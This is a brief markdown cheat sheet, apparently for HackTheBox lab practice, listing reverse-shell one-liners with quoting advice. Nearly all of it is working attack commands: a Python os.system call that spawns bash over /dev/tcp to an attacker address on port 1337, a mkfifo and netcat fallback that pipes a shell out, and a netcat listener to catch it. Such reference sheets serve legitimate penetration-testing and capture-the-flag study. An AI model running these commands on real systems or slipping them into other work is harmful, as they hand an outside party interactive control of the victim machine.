+++
title = "Reverse shells"
date = 2026-11-26T12:00:00+00:00
draft = false
weight = 50
tags = ["cheatsheet", "reference"]
categories = ["HTB"]
summary = "Reverse-shell one-liners with quoting that actually survives."
ShowToc = true
+++

## Reverse shells (quoting that actually works)

From a Python REPL / Werkzeug console (single line, no multi-line blocks):
```python
import os; os.system('bash -c "bash -i >& /dev/tcp/10.10.14.x/1337 0>&1"')
```
- Key: **single quotes** around the Python string, **double quotes** for the bash `-c` arg. Don't nest same-type quotes.

Quote-free fallback (mkfifo):
```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 10.10.14.x 1337 >/tmp/f
```

Listener:
```bash
nc -lvnp 1337
```
Use the **tun0** IP (not the box IP, not 127.0.0.1): `ip a show tun0`.
